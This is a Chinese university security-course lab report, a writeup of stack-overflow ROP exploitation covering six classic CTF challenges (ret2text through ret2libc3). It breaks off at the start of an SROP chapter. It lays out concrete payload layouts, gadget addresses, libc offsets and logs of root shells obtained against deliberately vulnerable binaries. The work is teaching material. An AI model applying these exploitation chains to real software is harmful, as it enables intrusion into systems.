---
title: "实验 2A：基于栈溢出的 ROP 利用"
subtitle: "《软件与系统安全》技术报告 —— 6 道基础题 + 高级题 SROP + 高级题 ret2dlresolve"
author: "于豪杰　中国科学院大学　学号 202628015059027"
date: "2026 年 12 月"
---

<!-- cover-break -->
```{=openxml}
<w:p><w:r><w:br w:type="page"/></w:r></w:p>
```

# 1 实验概述

## 1.1 实验要求与完成情况

课件第 5 页给出的 2A 要求是"完成给定的 ROP 攻击，写出 Writeup"，具体拆成两件事：

1. **复现课堂上讲授的 4~5 种 ROP 利用**：课堂一共讲了 6 种（ret2text、ret2shellcode、ret2syscall、ret2libc1/2/3），本报告把这 6 种全部复现，比下限多做一题；
2. **CTF-wiki 的中高级 ROP 利用任选一题，写出正文 4 页以上的报告**：要求是"任选一题"，本报告做了**两道高级题**——第 4 章 **SROP**（2016 年 360 春秋杯 `smallest`，13 页），第 5 章 **ret2dlresolve**（2015 XDCTF pwn200，三种 RELRO 变体对照），两章正文都远超 4 页。

此外按课件第 115 页"技术分享建议"的要求，第 6 章专门给出方法论层面的复盘：先讲清赛题条件、`How` 比 `What` 重要、给出不同思路的比较，最后落到可复用的 best practice。

| 课件要求 | 本报告对应位置 | 验收证据 |
|---|---|---|
| 复现 4~5 种课堂 ROP | 第 3 章（6 道题） | `docs/evidence/*.log`，每道题一条真实 shell |
| 中/高级 ROP 任选一题，正文 ≥4 页 | 第 4 章（SROP）+ 第 5 章（ret2dlresolve） | `docs/evidence/srop_*.log`、`ret2dlresolve_*.log` |
| 源码开源、Git 有完整提交记录 | 仓库地址见 1.4 | `git log`，按"环境 → 基础题 → SROP → 报告 → 视频"分步提交 |
| 演示视频 | 提交包 `ex2A_play.mp4` | `media/ex2a.cast` 录制：6 道基础题 + ret2dlresolve（No/Partial/Full RELRO 对照）+ SROP 运行日志 |
| 文档（PDF/DOCX） | 本文件 | `docs/report.md` 生成 |

## 1.2 复现清单

| # | 题目（ctf-challenges 路径） | 保护机制 | 利用要点 | 结果 |
|---|---|---|---|---|
| 1 | ret2text | NX / 无 Canary / 无 PIE | 直接跳到 `secure()` 里的 `system("/bin/sh")` | 拿到 shell |
| 2 | ret2shellcode | 可执行栈 / 无 Canary / 无 PIE | shellcode 经 `strncpy` 落到可执行 `buf2` | 拿到 shell |
| 3 | ret2syscall | NX / 无 Canary / 无 PIE / 静态链接 | 用 `pop` 系列 gadget 拼出 `execve` | 拿到 shell |
| 4 | ret2libc1 | NX / 无 Canary / 无 PIE | 复用程序里的 `system@plt` 与 `/bin/sh` | 拿到 shell |
| 5 | ret2libc2 | 同上 | 先用 `gets` 写 `/bin/sh` 到 `.bss`，再 `system(buf2)` | 拿到 shell |
| 6 | ret2libc3 | 同上，且无 `system`、无 `/bin/sh` | 泄漏 `puts` 地址算 libc base，二阶段拿 shell | 拿到 shell |
| 7 | SROP：2016 360 春秋杯 `smallest` | NX / 无 Canary / 无 PIE / 408 字节静态 | `rt_sigreturn` 一次性装载全部寄存器 → `execve` | 拿到 shell |
| 8 | ret2dlresolve：2015 XDCTF pwn200（No RELRO） | NX / 无 Canary / 无 PIE / No RELRO | 伪造符号表 + 重定位表，让链接器解析 `system` | 拿到 shell |
| 9 | 同题 Partial / Full RELRO 变体 | 同上，仅 RELRO 不同 | Partial 可打、Full（`BIND_NOW`）失效 | Partial 成功 / Full 对照组 |

上表 7 道题，加上第 5 章的 ret2dlresolve（3 种 RELRO 变体）与 4.8 节的 fuckup（静态分析），攻击脚本都在 `exp/` 下，一题一个文件，可以直接运行。

另外，ctf-wiki 该页"题目"一栏给的 32 位 SROP 题 **DEFCON 2015 `fuckup`** 也做了静态分析与利用方案（见 4.8），但本机模拟层无法执行 `rt_sigreturn`，因此只到"方案"、没有"结果"。

## 1.3 实验环境

实验环境做成了可复现的 Docker 镜像，仓库里是 `env/Dockerfile`：

| 组件 | 版本 | 说明 |
|---|---|---|
| 宿主机 | macOS 27.2.1 / arm64 | Apple Silicon |
| 容器用户态 | Ubuntu 22.04 amd64 | 经 Rosetta 运行 |
| 编译器 | gcc 11.4.0 | `-m32` 可用（`gcc-multilib`） |
| 32 位运行时 | glibc 2.35（i386） | `/lib/ld-linux.so.2` |
| 32 位执行 | qemu-i386 6.2 + `binfmt_misc` | i386 ELF 透明执行 |
| 64 位执行 | Rosetta（原生路径）/ qemu-x86_64 | SROP 题需 qemu 或原生 x86_64 |
| 脚本框架 | pwntools 4.15.1、ROPgadget 7.7 | |
| ret2libc3 的 libc | Ubuntu GLIBC 2.23-0ubuntu7 | 题目自带附件 |
| SROP 复现机 | TencentOS Server 4，x86_64，内核 6.6 | 需要真实内核执行 `rt_sigreturn` |

这里有一个必须交代的环境细节：**SROP 依赖内核真正实现 `rt_sigreturn`**。在 Apple Silicon 上，amd64 容器是 Rosetta 跑的，Rosetta 对 `rt_sigreturn` 的模拟不完整；退而用 `qemu-x86_64` 又被 qemu 内部断言拦下。因此 SROP 那道题放在一台原生 x86_64 Linux（内核 6.6）上复现，其余 6 道题都在本机 Docker 里完成。这不是"换个环境凑结果"，而是 SROP 这条攻击路径本身依赖信号返回帧的内核语义，换到一个内核真正实现了它的机器上，才是对题目条件的忠实复现——课件演示本身也是在 x86_64 的 Kali 虚拟机里做的。

## 1.4 代码仓库

所有代码、题目附件、报告源文件和录屏脚本都在同一个仓库：

> **https://github.com/LockiYu/EX2A-ROP**

目录结构：

```text
于豪杰_202628015059027_ex2A_src/
├── challenges/           # 题目附件（二进制 + 源码 + 自带 libc）
│   ├── ret2text/ ret2shellcode/ ret2syscall/ ret2libc1/ ret2libc2/ ret2libc3/
│   └── srop/smallest/ srop/fakeup/
├── exp/                  # 攻击脚本，一题一个
├── env/                  # Dockerfile、checksec、gdb 脚本、glibc 2.23
├── docs/                 # 本报告源文件、插图、取证日志
└── media/                # 演示脚本与录屏
```

# 2 背景与原理

## 2.1 从栈帧到返回地址

x86 的调用约定把返回地址压在栈上：`call func` 等价于 `push NEXT_INS; jmp func`，函数序言再 `push ebp; mov ebp, esp; sub esp, N` 建立自己的栈帧。函数尾声 `leave; ret` 先用 `ebp` 恢复 `esp`，再由 `ret` 弹出栈顶作为下一条指令地址。

关键在于：**局部变量和返回地址在同一块连续内存里，且局部变量地址更低**。图 1 是 32 位 `main` 的栈帧：`gets(buf)` 从 `buf` 起点向高地址写，写满 `ebp - buf` 个字节就正好压到保存的 `ebp`，再多 4 字节就覆盖返回地址。

![图 1　32 位 main 栈帧：从 buf 覆盖到返回地址](figures/fig1_stack.png){width=88%}

对这批题目，`ebp - buf = 0x6c`，因此"0x6c 字节填充 + 4 字节目标地址"是通用的覆盖骨架。这个值不是拍脑袋来的，`env/gdb_offset.sh` 会在 `call gets@plt` 处下断点实测：

```text
Breakpoint 1, 0x080486ae in main ()
ebp = 0x40800d48  buf(eax) = 0x40800cdc
ebp - buf = 0x6c
覆盖返回地址需要的填充 = 112 字节
```

顺带一提，这批 `main` 的 `buf` 是用 `lea eax,[esp+0x1c]` 算出来的，而 `main` 开头有 `and esp,0xfffffff0`（GCC 的 16 字节栈对齐）。这意味着 `buf` 到 `ebp` 的距离依赖于**进入 `main` 时 `esp` 的低 4 位**——这个细节会在 3.6 节 ret2libc3 的第二阶段里咬人。

## 2.2 五道保护机制与 checksec

课件第 8~12 页讲了五种机制，对应到这批题目：

| 机制 | 作用 | 本题里怎么看 | 怎么绕 |
|---|---|---|---|
| RELRO | 重定位表只读 | 全部 Partial RELRO，GOT 可写 | 本题用不到 GOT 改写，但 Partial 意味着 GOT 劫持可行 |
| Stack Canary | 返回前校验 cookie | 全部 `No canary found` | 不需要绕，直接覆盖 |
| NX / DEP | 数据段不可执行 | 除 ret2shellcode 外全部开启（`exec-stack`） | 用代码段已有的指令（ROP）或 ret2libc |
| PIE | 代码段随机基址 | 全部 `No PIE (0x8048000)` | 程序内地址是固定的，可直接硬编码/解析 |
| ASLR | 栈、堆、库随机 | 容器默认开启 | 栈地址要泄漏；libc 地址要泄漏 |

`env/checksec.py --table --brief` 的输出（每道题的完整 checksec 见 `docs/evidence/checksec.txt`）：

```text
ret2text       i386   NX          no-canary no-PIE RELRO=Partial
ret2shellcode  i386   exec-stack  no-canary no-PIE RELRO=Partial
ret2syscall    i386   NX          no-canary no-PIE RELRO=Partial
ret2libc1      i386   NX          no-canary no-PIE RELRO=Partial
ret2libc2      i386   NX          no-canary no-PIE RELRO=Partial
ret2libc3      i386   NX          no-canary no-PIE RELRO=Partial
srop-smallest  amd64  NX          no-canary no-PIE RELRO=None
srop-fakeup    i386   NX          no-canary no-PIE RELRO=None
```

这张表基本决定了每道题的解法边界：**没有 Canary，所以溢出必然可用；开了 NX，所以不能直接执行栈上的 shellcode；没有 PIE，所以程序自身的地址都能写死；ASLR 开着，所以涉及 libc 或栈地址时必须先泄漏。** 后面 6 道题的难度递增，本质就是"程序里现成的要素越来越少"。

## 2.3 ROP：为什么"拼指令"能绕过 NX

NX 挡的是"把数据当指令执行"，但它挡不住"把返回地址改成代码段里已有指令的地址"。ROP 的思想是：以 `ret` 为纽带，把代码段里以 `ret` 结尾的短指令序列（gadget）串起来，像搭积木一样拼出任意逻辑。

一个 gadget 干的事很小（`pop eax; ret`、`pop edx; pop ecx; pop ebx; ret`），但 `ret` 会不断从栈上取下一条地址，于是攻击者只用控制栈内容就能控制整个执行流。这就是 2A 所有题目的共同底座：**控制栈 = 控制程序**。

![图 2　三条 ret2libc 链：缺口越大，链越长](figures/fig2_chain.png){width=92%}

图 2 把 ret2libc 三道题的递进关系画在一起：程序里"现成可用的要素"越少，链就越长、越需要额外步骤（写字符串、泄漏地址）。

## 2.4 ELF 装入与虚拟内存实测

课件第 4 页把 2A 的学习目标写成三条：二进制程序（ELF/PE）的结构以及装入过程、现代操作系统的虚拟内存空间、二进制防护手段及防护目的。前面三节回答的是"是什么"，这一节换成"你手里能看到的证据"：所有输出都由 `env/vm_probe.sh` 在本机 Docker 内采集，原始文件在 `docs/evidence/vm/`。

### 2.4.1 装入按段，链接按节

`readelf -h` 先确认身份：`ELF32 / EXEC / Intel 80386`，入口 `0x8048500`，`Type` 是 `EXEC` 而不是 `DYN`——这就是"没有 PIE"在文件里的样子。真正决定"怎么装进内存"的是 program header，不是 section header：

```text
  INTERP         0x000154 0x08048154 0x08048154 0x00013 0x00013 R   0x1
  LOAD           0x000000 0x08048000 0x08048000 0x008cc 0x008cc R E 0x1000
  LOAD           0x000f08 0x08049f08 0x08049f08 0x00138 0x00160 RW  0x1000
  GNU_STACK      0x000000 0x00000000 0x00000000 0x00000 0x00000 RW  0x10
  GNU_RELRO      0x000f08 0x08049f08 0x08049f08 0x000f8 0x000f8 R   0x1
```

整个程序只被切成两段装入：`R E` 的代码段（`.text`、`.rodata`、`.plt` 因为权限相同被合并进来）和 `RW` 的数据段（`.data`、`.bss`、`.got`）。`0x1000` 的对齐说明映射粒度就是一页；`.data` 可写、`.bss` 能被清零，全来自第二段的 `RW`。

把四个目标放在一起，`GNU_STACK` 这一行直接解释了 checksec 里最容易被略过的一列：

| 目标 | `PT_LOAD` | `PT_GNU_STACK` | 与 checksec 的对应 |
|---|---|---|---|
| ret2text | `R E @0x8048000` + `RW @0x8049f08`，对齐 `0x1000` | `RW` | `NX enabled`：栈不可执行 |
| ret2shellcode | `R E @0x8048000` + `RW @0x8049f08`，对齐 `0x1000` | **`RWE`** | `Stack: Executable` / `exec-stack` |
| ret2libc3 | `R E @0x8048000` + `RW @0x8049f08`，对齐 `0x1000` | `RW` | `NX enabled` |
| smallest | **只有一段** `R E @0x400000`，对齐 `0x200000` | `RW` | `NX enabled`，且**没有任何可写段** |

一句话结论：`NX enabled` 与 `Stack: Executable` 不是 checksec 的额外判断，而是 `PT_GNU_STACK` 的标志位；ret2shellcode 之所以能跳到 `.bss` 执行，原因就写在这张表里；而 `smallest` 连一个 `RW` 段都没有，这就是第 4 章必须向栈要地址的文件级依据。

### 2.4.2 装入过程：从 `execve` 到第一条用户指令

执行 `./ret2text` 时，内核只做三件事：按 `PT_LOAD` 建立映射、发现有 `INTERP` 就加载 `/lib/ld-linux.so.2`、把控制权交给它。真正的"库装入"由动态链接器完成，打开它的日志就能看到：

```text
8:  find library=libc.so.6 [0]; searching
8:    trying file=/lib32/libc.so.6
8:  calling init: /lib/ld-linux.so.2
8:  calling init: /lib32/libc.so.6
```

再把系统调用这一层打开（i386 目标由 qemu 模拟，下面是 guest 视角的 `mmap2`），可以看清库是**按段贴上去**的：

```text
openat(AT_FDCWD, "/etc/ld.so.cache", ...)                            = 7
openat(AT_FDCWD, "/lib32/libc.so.6", ...)                            = 7
mmap2(NULL, 2295740, PROT_READ, MAP_PRIVATE|MAP_DENYWRITE, 7, 0)     = 0x3fd8e000   ← 整库预留
mmap2(0x3fdae000, 1564672, PROT_EXEC|PROT_READ, ..., MAP_FIXED)      = 0x3fdae000   ← 代码段 R E
mmap2(0x3ff2c000,  544768, PROT_READ, ..., MAP_FIXED)                = 0x3ff2c000   ← 只读数据
mmap2(0x3ffb2000,   12288, PROT_READ|PROT_WRITE, ..., MAP_FIXED)     = 0x3ffb2000   ← 数据段 RW
mmap2(0x3ffb5000,   38844, PROT_READ|PROT_WRITE, MAP_ANONYMOUS|..., MAP_FIXED) = 0x3ffb5000
```

三点值得记：

1. 先用 `PROT_READ` 预留整段地址，再用 `MAP_FIXED` 把每个段"钉"在预留区里——这就是"按 `p_vaddr` 布局落地"的具体做法；
2. 代码段是 `PROT_EXEC|PROT_READ`、数据段是 `PROT_READ|PROT_WRITE`、`.bss` 用匿名映射补零——NX 的"数据段不可执行"在系统调用层面就是这一行；
3. `ld.so.cache` 决定"找哪个 libc"。这正好解释了 3.6 节为什么要显式用题目自带的 2.23：**换一份 libc，`mmap2` 的地址和段内偏移全变，`system`/`puts` 的偏移也就全变了。**

### 2.4.3 地址空间布局与 ASLR

同一个程序连跑两次，看 `/proc/<pid>/maps`（这里用 amd64 的 `smallest`，Rosetta 按 guest 地址映射）：

```text
run1:  00400000-00401000 r-xp .../smallest   [vvar] edfc9228d000   [vdso] edfc9228f000   [stack] ffffc55e3000
run2:  00400000-00401000 r-xp .../smallest   [vvar] ff496f502000   [vdso] ff496f504000   [stack] ffffcae428000
```

- 代码段固定在 `0x400000`：`Type: EXEC`（无 PIE）意味着加载地址写死在 ELF 里，这就是第 3 章所有题都能把 `0x804863a`、`0x804a080` 直接写进 payload 的原因；
- `[vvar]`、`[vdso]`、`[stack]` 每次都不一样：ASLR 随机化的是**加载基址**，页内偏移不变，与课件第 10 页的说法一致；
- `[vdso]` 的存在还顺带指出了 SROP 的另一条路：程序可以通过 vDSO 里的 `__vdso_rt_sigreturn` 触发 sigreturn，而不必自己凑 `rax=15`。

`smap` 里的权限列与 2.2 节的表格一一对应：代码 `r-xp`、数据与栈 `rw-p`、`vdso` `r-xp`、`vvar` `r--p`。也就是说，"虚拟内存空间"并不是抽象概念，它是一条条带权限的映射。

### 2.4.4 这套环境测不到的部分

| 想测 | 结果 | 原因 |
|---|---|---|
| i386 目标的地址空间布局 | 测不到 | qemu-user 下 `/proc/<pid>/maps` 是宿主视图（二进制显示在 `0x6a0cd000` 这类地址），不是 guest 的 `0x08048000` |
| i386 目标的 ASLR | 测不到 | qemu 关掉了 guest 的地址随机化：两次运行 libc 都落在 `0x3fd8e000` |

所以布局与 ASLR 用 amd64 目标演示，i386 部分只讲 `readelf` 与 `ld.so` 的装入行为。这不是回避问题：**"模拟层与真机在地址随机化上不同"本身就是一条结论**——它正是第 4 章要把 SROP 换到真内核上验证的原因（见 1.3 节）。

### 2.4.5 本节小结

1. 装入以**段**为单位，权限来自 program header；`readelf -l` 就能预判一个程序"能不能执行栈和堆"。
2. NX 的开关是 `PT_GNU_STACK` 的一个字符（`RW` 与 `RWE`），这解释了六道题里为什么只有 ret2shellcode 能跑 shellcode。
3. `EXEC` 与 ASLR 的组合决定了 payload 里"哪些地址能写死、哪些必须泄漏"：第 3 章的硬编码、3.6 与第 4 章的泄漏，都源于这一节。

# 3 六道基础题复现

## 3.1 ret2text：程序自己带着 `system("/bin/sh")`

**赛题条件。** `main` 里有 `gets(buf)`，`buf` 到 `ebp` 距离 `0x6c`；`secure()` 里有一段完整的

```asm
0804863a:  mov dword ptr [esp], 0x8048763   ; "/bin/sh"
08048641:  call system@plt
```

保护只有 NX，且没有 PIE，所以 `0x804863a` 是一个可以写死的地址。

**利用思路。** 这是最简单的"要素齐全"情形：不需要 gadget，也不需要泄漏，只要把 `main` 的返回地址改成 `0x804863a`。跳过去时 `esp` 正好指向我们填充在返回地址之后的位置，`mov [esp], imm` 把参数就地写好，紧接着 `call system`——连栈对齐都不需要额外操心。

**payload。**

| 偏移 | 内容 | 长度 |
|---|---|---|
| 0x00 | `A` | 0x6c |
| 0x6c | `p32(0x0804863a)` | 4 |

**结果。**

```text
[*] system@plt            = 0x8048641
[*] 压参指令 mov [esp], … = 0x804863a
[*] payload = 112 字节填充 + p32(0x804863a)
Maybe I will tell you next time !PWNED
uid=0(root) gid=0(root) groups=0(root)
EXIT_OK
[✓] shell 取证成功
```

**小结。** 脚本里 `0x804863a` 不是抄课件的硬编码：`exp/ret2text.py` 用 capstone 在 `secure()` 里找"对 `system@plt` 的 `call`"，再取它的前一条压参指令，得到地址后再用 `need()` 断言必须等于课件里的 `0x804863a`。这样既证明理解了地址来源，又保证题目被换掉时脚本会立刻报错而不是悄悄跑偏。

## 3.2 ret2shellcode：让 `strncpy` 帮我们把 shellcode 搬进可执行段

**赛题条件。** 与上一题相比，程序里既没有 `system`，也没有 `/bin/sh`；但 `checksec` 显示 `exec-stack`，且 `main` 里 `gets(buf)` 之后紧跟一句 `strncpy(buf2, buf, 100)`，而 `buf2` 位于 `.bss`（`0x804a080`）。

**利用思路。** `strncpy` 等于程序免费提供了一个"把前 100 字节搬到可写可执行区域"的原语。于是攻击分两半同时完成：

1. payload 的前 100 字节放 shellcode，被 `strncpy` 原样复制到 `buf2`；
2. payload 继续溢出，把 `main` 的返回地址改成 `buf2`。

`gets` 负责写栈（溢出），`strncpy` 负责放 shellcode（装载），一次输入同时满足两个条件。shellcode 用 `shellcraft.i386.linux.sh()`，44 字节，远小于 `strncpy` 的 100 字节上限。

**payload。**

| 偏移 | 内容 | 长度 |
|---|---|---|
| 0x00 | shellcode | 44 |
| 0x2c | `A` | 0x6c - 44 = 68 |
| 0x6c | `p32(0x0804a080)` | 4 |

**结果。**

```text
[*] buf2 (.bss, 可写可执行) = 0x804a080
[*] shellcraft sh() = 44 字节，会被 strncpy 原样搬进 buf2
[*] payload = shellcode + 68 字节填充 + p32(0x804a080)
bye bye ~PWNED
uid=0(root) gid=0(root) groups=0(root)
EXIT_OK
[✓] shell 取证成功
```

**小结。** 这道题的教学价值在于"找原语"而不是"找漏洞"：漏洞只有 `gets` 一个，但 `strncpy` 这个看起来无害的拷贝，恰好把 NX 绕过所需的"可执行 + 可控内容"两个条件补上了。真实世界里这种"完美巧合"几乎不存在，但把"现有代码里有没有可复用的写原语"作为固定检查项，是很有用的习惯。

## 3.3 ret2syscall：没有 `system`，就自己拼系统调用

**赛题条件。** 静态链接的 `rop`，NX 开启、无 PIE、无 Canary。程序里没有 `system`，但有 `"/bin/sh"` 字符串（`0x80be408`）；因为是静态链接，代码段里 `pop` 系列 gadget 非常齐全。

**利用思路。** 绕过 libc，直接用系统调用 `execve("/bin/sh", NULL, NULL)`，需要 `eax=11, ebx=指向 "/bin/sh", ecx=0, edx=0`，最后 `int 0x80`。这个二进制里没有单独的 `pop ecx; ret`，但有一条"一次摆三个参数"的 gadget，正好省事：

```text
0x080bb196 : pop eax ; ret
0x0806eb90 : pop edx ; pop ecx ; pop ebx ; ret
0x08049421 : int 0x80
```

**payload。**

| 偏移 | 内容 |
|---|---|
| 0x00 | `A` × 0x70 |
| 0x70 | `pop eax` = 0x080bb196，然后 `11`（execve） |
| 0x78 | `pop edx/ecx/ebx` = 0x0806eb90，然后 `0`、`0`、`0x80be408` |
| 0x88 | `int 0x80` = 0x08049421 |

参数顺序要小心：`pop edx; pop ecx; pop ebx` 的弹出顺序与 C 语言 `execve(path, argv, envp)` 的参数顺序相反，所以压栈顺序是 `edx, ecx, ebx`（即 `envp, argv, path`）。

**结果。**

```text
[*] 静态链接，"/bin/sh" = 0x80be408
[*] gadgets: pop eax=0x80bb196, pop edx/ecx/ebx=0x806eb90, int 0x80=0x8049421
[*] payload 长度 140 字节
PWNED
uid=0(root) gid=0(root) groups=0(root)
EXIT_OK
[✓] shell 取证成功
```

**小结。** 这道题第一次体现出"链"的思想：返回地址不再是单个目标，而是一串地址。gadget 用 pwntools 的 `ROP.find_gadget()` 现场搜索而不是抄固定值，同时用 `need()` 断言与课件一致。还有一个容易忽略的点：静态链接的二进制里 `int 0x80` 可能有很多条，要选能正常返回/触发的那个，脚本里取的是 `ROPGadget` 报告的第一个 `int 0x80`。

## 3.4 ret2libc1：复用 PLT 里的 `system`

**赛题条件。** NX 开启、无 PIE；程序里没有直接调用 `system("/bin/sh")` 的代码路径（`secure()` 里是 `system("shell!?")`，且被 `scanf` 的随机数分支挡住），但 `system@plt`（`0x8048460`）和字符串 `"/bin/sh"`（`0x8048720`）都在。

**利用思路。** 既然调用点不可控，就自己造调用：把返回地址改成 `system@plt`，并在它后面按 cdecl 约定摆好"返回地址占位 + 参数"。`system` 返回时会跳到占位地址（`0xdeadbeef`），但我们已经在 shell 里了，返回地址写什么无所谓。

**payload。**

| 偏移 | 内容 | 说明 |
|---|---|---|
| 0x00 | `A` × 0x70 | 填充 |
| 0x70 | `0x08048460` | `system@plt` |
| 0x74 | `0xdeadbeef` | `system` 的返回地址（占位） |
| 0x78 | `0x08048720` | 参数，指向 `"/bin/sh"` |

**结果。**

```text
[*] system@plt = 0x8048460, "/bin/sh" = 0x8048720
[*] 栈帧：[system@plt][0xdeadbeef][/bin/sh]
PWNED
uid=0(root) gid=0(root) groups=0(root)
EXIT_OK
[✓] shell 取证成功
```

**小结。** "调用一个函数"在栈上就是三个格子：函数地址、返回地址、参数。记住这个三元组，后面所有链都只是在它前后加料。

## 3.5 ret2libc2：`system` 有，`/bin/sh` 没有

**赛题条件。** 与 ret2libc1 相比，`system@plt` 仍在（`0x8048490`），但程序里不再有 `"/bin/sh"` 字符串；`.bss` 里有 `buf2`（`0x804a080`），且 `main` 里可用的 PLT 函数包含 `gets`（`0x8048460`）。

**利用思路。** 先让程序自己读一个 `"/bin/sh"` 到 `buf2`，再调 `system(buf2)`。两条调用串成一条链，中间的衔接是"把 `gets` 的参数顶掉"：

```text
[gets@plt] [pop ebx; ret] [buf2] [system@plt] [0xdeadbeef] [buf2]
```

执行顺序：`gets(buf2)` 读入 `"/bin/sh"`（从 stdin 再读一行）→ 返回后 `pop ebx; ret` 把 `buf2` 弹进 `ebx`（纯粹为了消耗掉这个参数）→ `system(buf2)`。这里的 gadget 是 `0x804843d` 的 `pop ebx; ret`。

**payload。**

| 偏移 | 内容 |
|---|---|
| 0x00 | `A` × 0x70 |
| 0x70 | `0x08048460`（gets@plt） |
| 0x74 | `0x0804843d`（pop ebx; ret） |
| 0x78 | `0x0804a080`（buf2，gets 的参数） |
| 0x7c | `0x08048490`（system@plt） |
| 0x80 | `0xdeadbeef` |
| 0x84 | `0x0804a080`（buf2，system 的参数） |

**结果。**

```text
[*] gets@plt = 0x8048460, system@plt = 0x8048490, buf2 = 0x804a080
[*] 用来顶掉 gets 参数的 gadget：pop ebx; ret @ 0x804843d
[*] payload 长度 136 字节；随后再把 "/bin/sh" 喂给链上的 gets
PWNED
uid=0(root) gid=0(root) groups=0(root)
EXIT_OK
[✓] shell 取证成功
```

**小结。** 这道题的关键不是 gadget 本身，而是 **I/O 时序**：payload 和 `"/bin/sh"` 要分两次送，第一次给 `main` 的 `gets`，第二次给链上的 `gets`。第一次尝试时两行一起写进去，结果链上的 `gets` 拿到的是空——因为题目 `setvbuf(stdin, 0, 1, 0)` 是行缓冲，两行都被第一个 `gets` 吸进了 stdio 缓冲区。这个坑在 3.7 节的"工程细节"里还会再出现一次。

## 3.6 ret2libc3：`system` 和 `/bin/sh` 都不在，只能先泄漏

**赛题条件。** 程序里既没有 `system@plt`，也没有 `"/bin/sh"`，只有 `puts`/`gets`/`printf`。NX 开启、无 PIE、无 Canary；题目附件里带了一份 glibc 2.23（Ubuntu GLIBC 2.23-0ubuntu7）供离线算偏移。

**利用思路。** 分两阶段：

* **阶段 1（泄漏）**：`puts` 的 GOT 里放着它解析后的真实地址。构造 `[puts@plt][main][puts@got]`，等于调用 `puts(puts_got)`，把 `puts` 的 4 字节地址当字符串打印出来，然后返回 `main` 重新来一次。
* **阶段 2（计算 + 利用）**：`libc_base = leaked - libc.symbols["puts"]`，再 `system = libc_base + offset(system)`、`"/bin/sh" = libc_base + offset("/bin/sh")`，第二次溢出直接 `[system][0xdeadbeef]["/bin/sh"]`。

**必须处理的坑：第二阶段偏移变了。** `main` 开头是

```asm
08048618:  push ebp
08048619:  mov ebp, esp
0804861b:  and esp, 0xfffffff0     ; 16 字节栈对齐
0804861e:  add esp, 0xffffff80
```

`buf` 是用 `lea eax,[esp+0x1c]` 算的，所以 `buf` 到 `ebp` 的距离随"进入 `main` 时 `esp % 16` 的取值"变化：

* 第一次 `main` 由 `__libc_start_main` 正常 `call` 进来，实测 `ebp - buf = 0x6c`，填充 `0x70`；
* 第二次 `main` 是被我们用 `ret` 拐进来的，对齐差了 8 字节，实测 `ebp - buf = 0x64`，填充 `0x68`。

用错误的偏移覆盖，会差 8 字节落到 `saved ebp` 上，程序直接 SIGSEGV。脚本的处理是"按 `0x68 / 0x70` 依次尝试，第一次拿到正常 shell 就停"，并在日志里打印命中的是哪个偏移，避免把一次侥幸当成规律。

**payload。**

阶段 1：

| 偏移 | 内容 |
|---|---|
| 0x00 | `A` × 0x70 |
| 0x70 | `puts@plt` = 0x08048460 |
| 0x74 | `main` = 0x08048618 |
| 0x78 | `puts@got` = 0x0804a018 |

阶段 2（偏移按实测）：

| 偏移 | 内容 |
|---|---|
| 0x00 | `A` × 0x68（命中时） |
| 0x68 | `libc_base + 0x3ada0`（system） |
| 0x6c | `0xdeadbeef` |
| 0x70 | `libc_base + 0x15b82b`（"/bin/sh"） |

**结果。**

```text
[+] leak: puts = 0x3f6a4ca0 → libc base = 0x3f645000
[*] 第二阶段：填充 0x68 字节，栈帧 [system=0x3f67fda0][0xdeadbeef][/bin/sh=0x3f7a082b]
[+] 第二阶段偏移 0x68 命中，拿到 shell
PWNED
uid=0(root) gid=0(root) groups=0(root)
EXIT_OK
[✓] shell 取证成功
```

脚本里有一道自检：`libc_base & 0xFFF` 必须为 0。因为 libc 基址一定是页对齐的，如果泄漏的符号偏移和实际加载的 libc 版本不一致，算出来的 base 几乎不可能页对齐。这条断言把"版本不匹配"这种最隐蔽的失败变成了一眼可见的错误。

**关于 libc 版本。** 题目自带的是 2.23-0ubuntu7，而容器里的 32 位 glibc 是 2.35，两者的 `system`/`puts`/`"/bin/sh"` 偏移都不同。为了让偏移与题目附件严格一致，运行时显式用 2.23 的 `ld-2.23.so` 作为解释器、用题目自带的 `libc.so` 作为 `libc.so.6`（`env/glibc-2.23-i386/`）。这样阶段 2 的偏移就完全来自题目附件，写进报告的数字可复现、可核对。

## 3.7 六道题的横向对比

| 题目 | 程序里有什么 | 缺什么 | 补缺手段 | 链长 |
|---|---|---|---|---|
| ret2text | `system("/bin/sh")` 调用点 | —— | 直接跳 | 1 |
| ret2shellcode | 可执行堆区 + `strncpy` | shellcode | 自带 shellcode | 1 + 数据 |
| ret2syscall | 静态链接、`/bin/sh`、完整 gadget | 调用 `system` 的能力 | 自己拼 `execve` | 4 段 |
| ret2libc1 | `system@plt`、`"/bin/sh"` | 调用点 | 自建栈帧 | 3 |
| ret2libc2 | `system@plt`、`gets@plt` | `"/bin/sh"` | 先写字符串 | 6 |
| ret2libc3 | 只有 `puts`/`gets`/`printf` | `system`、`"/bin/sh"`、libc 地址 | 泄漏 + 二阶段 | 3 + 3 |
| SROP | 一条 `read` + 一条 `ret` | 几乎所有东西 | `rt_sigreturn` 装载寄存器 | 3 个 sigcontext |

从第 1 题到第 7 题，"现成要素"单调减少，"自建结构"单调增加。这个递进关系本身就是 2A 想讲的东西：**漏洞利用的难度不取决于漏洞本身，而取决于程序里还剩下多少可以复用的东西。**

# 4 高级题：SROP（sigreturn-oriented programming）

本章是课件要求的"中高级 ROP 任选一题，正文 4 页以上"的正文。所选题目是 CTF-wiki 高级 ROP 章节的 SROP 示例——**2016 年 360 春秋杯 `smallest`**（附件见 `challenges/srop/smallest/`）。

## 4.1 赛题条件

先把题目的"家底"摆清楚，因为 SROP 的解法几乎是这道题的形状决定的。

`smallest` 是一个 **408 字节** 的 64 位 ELF，只有两个 program header：

```text
Type    Offset   VirtAddr           FileSiz  MemSiz  Flg  Align
LOAD    0x000000 0x0000000000400000 0x0000c1 0x0000c1 R E  0x200000
GNU_STACK 0x000000 0x0000000000000000 0x000000 0x000000 RW  0x10
```

保护机制：`NX enabled`、`No canary found`、`No PIE (0x400000)`、`No RELRO`。注意它**没有可写段**（没有 `.data`、`.bss`），也**没有动态链接**——没有 libc 可以 ret2libc，没有可写的 BSS 可以放字符串。

整个 `.text` 只有 17 字节，入口 `0x4000b0`，反汇编就是全部代码：

```asm
00000000004000b0 <.text>:
  4000b0:  48 31 c0        xor    rax, rax        ; rax = 0 → read
  4000b3:  ba 00 04 00 00  mov    edx, 0x400      ; count = 0x400
  4000b8:  48 89 e6        mov    rsi, rsp        ; buf = 当前栈顶
  4000bb:  48 89 c7        mov    rdi, rax        ; fd = 0
  4000be:  0f 05           syscall
  4000c0:  c3              ret
```

